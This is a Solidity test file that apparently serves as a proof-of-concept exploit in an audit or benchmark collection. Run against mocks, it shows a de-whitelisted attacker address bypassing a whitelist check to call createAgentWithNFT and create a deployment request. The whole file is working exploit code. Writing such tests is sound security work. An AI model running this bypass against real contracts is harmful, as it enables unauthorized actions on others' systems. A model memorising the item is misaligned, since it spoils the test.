// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_485_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 1);

        blueprint.addWhitelistAddress(attacker);
        blueprint.deleteWhitelistAddress(attacker);
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker still whitelisted");

        bytes32 pid = keccak256("whitelist-bypass");
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid,
            "base64Proposal",
            address(0),
            "serverURL",
            uint256(1)
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0),
            "no deployment request created"
        );
    }
}
